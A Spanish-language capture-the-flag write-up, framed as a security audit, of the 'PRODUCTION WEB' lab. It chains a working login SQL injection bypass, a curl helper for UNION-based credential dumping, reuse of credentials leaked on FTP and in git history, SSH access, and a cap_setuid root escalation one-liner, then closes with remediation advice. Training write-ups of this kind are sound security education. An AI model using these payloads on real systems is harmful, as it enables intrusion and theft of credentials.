# PRODUCTION WEB — Auditoría de Seguridad Blackbox

| Campo | Detalle |
|---|---|
| **Laboratorio** | PRODUCTION WEB — Whoami-Labs |
| **Dificultad** | Insane (8/8) |
| **MITRE ATT&CK** | T1548 — Abuse Elevation Control Mechanism |
| **NIST** | OM-ADM-001 (System Administrator) |
| **Objetivo** | `172.17.0.2` |
| **Fecha de auditoría** | 18 de diciembre de 2026 |
| **Autor** | chifay |
| **Enfoque** | Blackbox externo (sin acceso previo al código fuente de la aplicación) |
| **Resultado** | Compromiso total del host: acceso como `prod-web-repo` y escalada a `root` |
| **Nota de publicación** | Credenciales, secretos y contenido interno de las flags redactados para su publicación. |

---

## 1. Resumen ejecutivo

El entorno auditado exponía tres servicios en la interfaz de red: **FTP (21/tcp)**, **SSH (22/tcp)** y **HTTP (80/tcp)**. La aplicación web era un panel de gestión de infraestructura con formulario de inicio de sesión y un dashboard con un buscador de servidores.

La auditoría permitió encadenar debilidades de distinta naturaleza hasta comprometer completamente el servidor:

1. **Inyección SQL en el inicio de sesión** que permitió omitir la autenticación y acceder al dashboard como el usuario `arnoldo.admin`.
2. **Inyección SQL basada en UNION** en el parámetro `search` del directorio de servidores, que permitió extraer el esquema de la base de datos `production_db` y volcar credenciales en texto claro de la tabla `usuarios`.
3. **Reutilización de la credencial de `arnoldo.admin` en el servicio FTP**, donde se encontró una nota de despliegue que apuntaba al repositorio oficial de GitHub de la empresa (`soportewhoamilabs`).
4. **Fuga de credenciales en el historial de Git** del repositorio público `produccion`: el archivo `.env.example` exponía `USER=[REDACTADO]`, y el `package.json` revelaba el nombre de cuenta `prod-web-repo`.
5. **Acceso SSH como `prod-web-repo`** con la credencial filtrada, obteniendo la flag de usuario.
6. **Enumeración de Linux capabilities** mediante `getcap`: la herramienta interna `/opt/dev-tools/runner` tenía asignada `cap_setuid=ep`.
7. **Abuso de `cap_setuid`** ejecutando código Python con el intérprete `runner` para llamar a `os.setuid(0)` y leer `/root/root.txt`, obteniendo la flag de `root`.

---

## 2. Cadena de ataque

```text
[Reconocimiento]
   nmap 172.17.0.2  ->  21/FTP, 22/SSH, 80/HTTP
          |
          v
[SQLi en login]  admin' OR '1'='1'-- -  ->  dashboard como arnoldo.admin
          |
          v
[SQLi UNION en ?page=servers&search=]
   information_schema  ->  production_db.usuarios  ->  credenciales en texto claro
          |
          v
[FTP 21/tcp]  arnoldo.admin  ->  deployments/2026/q1/logs/notas_despliegue.txt
          |
          v
[OSINT GitHub]  github.com/soportewhoamilabs/produccion
   git history: +USER=[REDACTADO]
   package.json: "user": "prod-web-repo"
          |
          v
[SSH 22/tcp]  prod-web-repo  ->  user{REDACTADO}
          |
          v
[Privilege Escalation]  /opt/dev-tools/runner cap_setuid=ep
   Python -c 'os.setuid(0)'  ->  root{REDACTADO}
```

| Fase | Vulnerabilidad / Técnica | Resultado |
|---|---|---|
| 1 | Reconocimiento de servicios | FTP, SSH y Apache identificados |
| 2 | SQL Injection en autenticación | Acceso al dashboard como `arnoldo.admin` |
| 3 | SQL Injection UNION-based | Volcado de credenciales de `production_db.usuarios` |
| 4 | Enumeración FTP | Nota de despliegue con referencia a GitHub |
| 5 | OSINT / Git history leak | Credencial SSH de `prod-web-repo` |
| 6 | Acceso SSH | Flag de usuario |
| 7 | Linux Capabilities Abuse (`cap_setuid`) | Escalada a `root` y flag final |

---

## 3. Reconocimiento

Se realizó un escaneo de puertos y detección de versiones sobre el objetivo:

```bash
nmap -Pn -sV -p21,22,80 172.17.0.2
```

Resultado principal:

| Puerto | Estado | Servicio | Versión |
|---|---|---|---|
| 21/tcp | open | ftp | vsftpd 3.0.3 |
| 22/tcp | open | ssh | OpenSSH 9.2p1 Debian 2+deb12u10 |
| 80/tcp | open | http | Apache httpd 2.4.67 (Debian) |

La web se identificó como **PRODUCTION WEB | Whoami-Labs**, con un formulario de autenticación por `POST` que utiliza los campos `username` y `password`. La cookie de sesión `PHPSESSID` se emitía sin los atributos `HttpOnly` ni `Secure`.

El acceso anónimo al servicio FTP fue rechazado con `530 Login incorrect.`.

![Reconocimiento de puertos y servicios con Nmap](capturas/01-reconocimiento-nmap.png)

---

## 4. Acceso inicial — SQL Injection en el login

El formulario de acceso envía credenciales mediante `POST` a `/`. Al probar una comilla simple se observó comportamiento propio de una consulta SQL concatenada. Se utilizó el payload clásico de bypass de autenticación:

```text
username=admin' OR '1'='1'-- -
password=x
```

El servidor respondió con `HTTP/1.1 302 Found` y `Location: dashboard.php`, creando una sesión válida. Al consultar el dashboard con la cookie obtenida, la aplicación mostraba la identidad **`arnoldo.admin`** con el rol **`FTP Backup Admin`**.

```bash
curl -s -o /dev/null -D - -c cookies.txt \
  -d "username=admin' OR '1'='1'-- -&password=x" http://172.17.0.2/ \
  | grep -Ei '^HTTP|^Location|^Set-Cookie'

curl -s -b cookies.txt "http://172.17.0.2/dashboard.php?page=home" \
  | grep -oE "arnoldo\.admin|FTP Backup Admin"
```

![Bypass de autenticación mediante SQL Injection](capturas/02-login-sqli-bypass.png)

---

## 5. SQL Injection UNION-based en el directorio de servidores

Dentro del dashboard, la sección `?page=servers` dispone de un buscador por nombre de host o IP mediante el parámetro GET `search`.

### 5.1 Confirmación de la inyección y columnas

Al inyectar una comilla simple (`search='`) la aplicación devolvía el error de MariaDB:

```text
You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near ''' at line 1
```

Además, el código HTML incluía un comentario de depuración que revelaba la consulta legítima y, por tanto, el número y nombre de columnas:

```html
<!-- DEBUG: SELECT id, server_name, ip_address, status FROM servers LIMIT 10 -->
```

La consulta devuelve **4 columnas** (`id`, `server_name`, `ip_address`, `status`). La segunda columna se refleja en el HTML dentro de un `<td style="font-weight: 600;">`, lo que permitió construir una función auxiliar para extraer valores directamente:

```bash
URL=172.17.0.2/dashboard.php
q(){ curl -s -b cookies.txt --get -d page=servers \
  --data-urlencode "search=x' UNION SELECT $1-- -" $URL \
  | grep -oP '(?<=600;">).*(?=</td>)'; }
```

![Error SQL y comentario DEBUG que revelan la consulta y sus 4 columnas](capturas/03-sqli-error-columnas.png)

### 5.2 Enumeración de la base de datos

Con el patrón `x' UNION SELECT <columnas>-- -` se enumeró la versión, base de datos, usuario de base de datos y tablas:

```bash
q "1,version(),3,4"
q "1,database(),3,4"
q "1,user(),3,4"
q "1,group_concat(table_name),table_schema,4 FROM information_schema.tables WHERE table_schema=database()"
```

Resultados:

| Consulta | Resultado |
|---|---|
| `version()` | `10.11.14-MariaDB-0+deb12u2` |
| `database()` | `production_db` |
| `user()` | `guest@localhost` |
| Tablas | `usuarios,servers` |

![Enumeración de versión, base de datos y tablas mediante UNION SELECT](capturas/04-sqli-union-enumeracion.png)

### 5.3 Volcado de credenciales

Se enumeraron las columnas de la tabla `usuarios` (`id`, `username`, `password`, `rol`) y se extrajeron todos los registros:

```bash
q "1,group_concat(column_name),table_name,4 FROM information_schema.columns \
  WHERE table_schema=database() AND table_name='usuarios'"

q "1,group_concat(concat_ws(':',username,password,rol)),'usuarios',4 FROM usuarios" \
  | tr ',' '\n'
```

Credenciales obtenidas:

| Usuario | Contraseña | Rol |
|---|---|---|
| `arnoldo.admin` | `[REDACTADO]` | FTP Backup Admin |
| `maria.dev` | `[REDACTADO]` | Developer |
| `carlos.sys` | `[REDACTADO]` | SysAdmin |

Las contraseñas se almacenaban **en texto claro** en la base de datos.

![Enumeración de columnas y volcado de credenciales de usuarios](capturas/05-sqli-dump-credenciales.png)

---

## 6. Enumeración del servicio FTP

Se probaron las credenciales extraídas contra el servicio FTP. La cuenta **`arnoldo.admin`** autenticó correctamente (`230 Login successful`). Las cuentas `maria.dev` y `carlos.sys` fueron rechazadas.

En el servidor FTP se listaron los directorios `config`, `deployments` y `scripts`. Dentro de `deployments/2026/q1/logs/` se encontraba el archivo `notas_despliegue.txt`, que se descargó:

```text
ftp -n 172.17.0.2
user arnoldo.admin [REDACTADO]
ls
cd deployments/2026/q1/logs
ls
get notas_despliegue.txt
bye
```

![Acceso al FTP con las credenciales de arnoldo.admin y descarga de la nota](capturas/06-ftp-acceso-backups.png)

El contenido de la nota indicaba que las credenciales del servidor de despliegue y la documentación de arquitectura se habían movido al repositorio oficial de GitHub de la empresa, identificado como **`soportewhoamilabs`**, en el último commit:

```bash
fold -s -w 120 notas_despliegue.txt
```

![Contenido de notas_despliegue.txt con la referencia al repositorio de GitHub](capturas/07-nota-despliegue-osint.png)

---

## 7. OSINT en el repositorio público de GitHub

A partir del usuario `soportewhoamilabs` se consultaron los repositorios públicos mediante la API de GitHub:

```bash
curl -s https://api.github.com/users/soportewhoamilabs/repos \
  | grep -E '"name"|"description"'
```

Se identificaron tres repositorios: `database`, `produccion` y `soportewhoamilabs`.

![Enumeración de repositorios públicos de soportewhoamilabs](capturas/08-osint-github-repos.png)

El repositorio `produccion` resultó relevante. Se clonó y se revisó su historial de commits:

```bash
git clone https://github.com/soportewhoamilabs/produccion.git
cd produccion
git log --oneline --all
git log -p --all -- .env.example | grep -E 'commit |USER='
```

El commit `cdab6bb` (**Update .env.example**) añadió una credencial en el archivo de ejemplo:

```env
USER=[REDACTADO]
```

![Historial de Git con la fuga de la credencial USER en .env.example](capturas/09-osint-fuga-credenciales-git.png)

Además, el archivo `package.json` del repositorio revelaba el nombre de cuenta `prod-web-repo`:

```json
{
  "name": "prod-web-repo",
  "user": "prod-web-repo",
  ...
}
```

La combinación del nombre de usuario `prod-web-repo` y la contraseña filtrada en `.env.example` permitió preparar el acceso por SSH.

![package.json y .env.example relacionando la cuenta prod-web-repo con la credencial filtrada](capturas/10-osint-package-json.png)

---

## 8. Acceso SSH y flag de usuario

Con la credencial filtrada se inició sesión SSH en el objetivo:

```bash
sshpass -p '[REDACTADO]' ssh -o StrictHostKeyChecking=no \
  -o LogLevel=ERROR prod-web-repo@172.17.0.2
```

La sesión se estableció como `uid=1001(prod-web-repo)` en el host `production-web`. En el directorio home del usuario se encontraba el archivo `user.txt`, legible únicamente por `prod-web-repo`:

```bash
id
ls -la
cat user.txt
```

Flag de usuario obtenida:

```text
user{REDACTADO}
```

![Acceso SSH como prod-web-repo y lectura de la flag de usuario](capturas/11-ssh-user-flag.png)

---

## 9. Escalada de privilegios — Abuso de Linux Capabilities

### 9.1 Enumeración de capabilities

En la sesión SSH se enumeraron las Linux capabilities asignadas a binarios del sistema:

```bash
/usr/sbin/getcap -r / 2>/dev/null
ls -la /opt/dev-tools/
```

Resultado:

```text
/usr/bin/date cap_sys_time=ep
/usr/bin/top cap_sys_nice=ep
/usr/bin/nano cap_audit_write=ep
/opt/dev-tools/runner cap_setuid=ep
```

La herramienta interna `/opt/dev-tools/runner` (un intérprete de Python de 6.8 MB, propiedad de `root`) tenía la capability **`cap_setuid=ep`**, lo que le permite cambiar su UID a cualquier otro, incluido `0` (`root`).

![Enumeración de capabilities y hallazgo de cap_setuid en /opt/dev-tools/runner](capturas/12-privesc-capacidades.png)

### 9.2 Explotación de `cap_setuid`

Al tratarse de un intérprete de Python, fue posible ejecutar código arbitrario con la capability activa y llamar a `os.setuid(0)` antes de leer el archivo de flag de `root`:

```bash
/opt/dev-tools/runner -c 'import os; os.setuid(0); print(os.popen("id; cat /root/root.txt").read())'
```

Salida:

```text
uid=0(root) gid=1001(prod-web-repo) groups=1001(prod-web-repo)
root{REDACTADO}
```

El proceso obtuvo UID `0` y se pudo leer `/root/root.txt`, que solo es accesible por `root` (`-r--------`).

![Abuso de cap_setuid con /opt/dev-tools/runner y obtención de la flag de root](capturas/13-escalada-root-flag.png)

---

## 10. Flags obtenidas y validación

| Nivel | Flag |
|---|---|
| Usuario (`prod-web-repo`) | `user{REDACTADO}` |
| Root | `root{REDACTADO}` |

Ambas flags fueron ingresadas y validadas correctamente en el laboratorio, obteniendo la confirmación de compromiso a nivel Insano:

![Validación de las flags de usuario y root en el laboratorio](capturas/14-validacion-flags.png)

---

## 11. Hallazgos y recomendaciones

| # | Severidad | Hallazgo | Evidencia | Recomendación |
|---|---|---|---|---|
| 1 | Crítica | **SQL Injection en el inicio de sesión** que permite bypass de autenticación | Captura 02 | Usar consultas parametrizadas/prepared statements; validar y escapar entradas; no construir SQL por concatenación. |
| 2 | Crítica | **SQL Injection UNION-based** en el parámetro `search` de `dashboard.php?page=servers` | Capturas 03–05 | Parametrizar todas las consultas; restringir privilegios del usuario de BD; aplicar validación de entrada y pruebas SAST/DAST. |
| 3 | Crítica | **Contraseñas almacenadas en texto claro** en `production_db.usuarios` | Captura 05 | Almacenar únicamente hashes robustos (Argon2id o bcrypt con coste adecuado y salt único); nunca cifrado reversible ni texto claro. |
| 4 | Crítica | **Credenciales filtradas en un repositorio público de GitHub** (`.env.example` con `USER=[REDACTADO]`) | Capturas 09–10 | Revocar y rotar la credencial de inmediato; eliminar secretos del historial de Git (git-filter-repo/BFG); usar un gestor de secretos; activar secret scanning y revisión en CI/CD. |
| 5 | Alta | **Errores SQL detallados y comentarios DEBUG** que exponen la consulta y facilitan la explotación | Captura 03 | Deshabilitar la visualización de errores de base de datos en producción; eliminar comentarios de depuración del código desplegado. |
| 6 | Alta | **Reutilización de credenciales y FTP en texto claro** con acceso a documentos internos | Capturas 06–07 | Deshabilitar FTP y migrar a SFTP/FTPS con autenticación por clave; credenciales únicas por servicio y mínimo privilegio; no almacenar notas con pistas de infraestructura en el FTP. |
| 7 | Crítica | **Capability `cap_setuid=ep` asignada a un intérprete Python genérico** (`/opt/dev-tools/runner`) | Capturas 12–13 | Eliminar la capability; si se requiere una función concreta, implementar un binario mínimo con privilegios acotados y sin intérprete embebido; revisar periódicamente capabilities con `getcap`. |
| 8 | Media | **Otras capabilities asignadas innecesariamente** (`date cap_sys_time`, `top cap_sys_nice`, `nano cap_audit_write`) | Captura 12 | Aplicar el principio de mínimo privilegio y retirar capabilities que no sean estrictamente necesarias. |
| 9 | Media | **Cookie de sesión `PHPSESSID` sin `HttpOnly`, `Secure` ni `SameSite`** | Cabeceras HTTP del login | Configurar atributos de cookie seguros (`HttpOnly`, `Secure`, `SameSite=Lax/Strict`) y regenerar el ID de sesión tras autenticación. |
| 10 | Media | **Autenticación SSH con contraseña** y política débil (credencial filtrada reutilizada) | Captura 11 | Migrar a autenticación por clave pública; deshabilitar `PasswordAuthentication`; limitar acceso por red; monitorizar intentos fallidos. |

---

## 12. Índice de evidencias

| Evidencia | Descripción |
|---|---|
| `capturas/01-reconocimiento-nmap.png` | Escaneo Nmap con puertos y versiones de servicios |
| `capturas/02-login-sqli-bypass.png` | Bypass de login con SQLi y sesión como `arnoldo.admin` |
| `capturas/03-sqli-error-columnas.png` | Error SQL y comentario DEBUG con la consulta de 4 columnas |
| `capturas/04-sqli-union-enumeracion.png` | Enumeración de versión, base de datos, usuario y tablas |
| `capturas/05-sqli-dump-credenciales.png` | Columnas de `usuarios` y volcado de credenciales |
| `capturas/06-ftp-acceso-backups.png` | Login FTP como `arnoldo.admin` y descarga de la nota |
| `capturas/07-nota-despliegue-osint.png` | Contenido de `notas_despliegue.txt` con la referencia a GitHub |
| `capturas/08-osint-github-repos.png` | Repositorios públicos de `soportewhoamilabs` |
| `capturas/09-osint-fuga-credenciales-git.png` | Historial Git con la fuga de `USER` en `.env.example` |
| `capturas/10-osint-package-json.png` | `package.json` con la cuenta `prod-web-repo` y valor filtrado |
| `capturas/11-ssh-user-flag.png` | Acceso SSH y flag de usuario |
| `capturas/12-privesc-capacidades.png` | Enumeración de capabilities y hallazgo de `cap_setuid=ep` |
| `capturas/13-escalada-root-flag.png` | Explotación de `cap_setuid` y flag de root |
| `capturas/14-validacion-flags.png` | Validación de las flags de usuario y root en el laboratorio |

---

## 13. Conclusión

El laboratorio **PRODUCTION WEB** demuestra cómo una cadena de debilidades aparentemente independientes —SQL Injection, almacenamiento inseguro de credenciales, reutilización de contraseñas, fuga de secretos en un repositorio público y una capability excesiva— conduce al compromiso total de un entorno de producción. La explotación no dependió de una única vulnerabilidad crítica, sino de la combinación de fallos en aplicación, base de datos, gestión de secretos, servicio FTP y configuración de privilegios Linux.

La corrección debe abordarse de forma integral: parametrización de consultas, hashing de contraseñas, gestión y rotación de secretos, eliminación de servicios inseguros y aplicación estricta del principio de mínimo privilegio en capabilities del sistema.
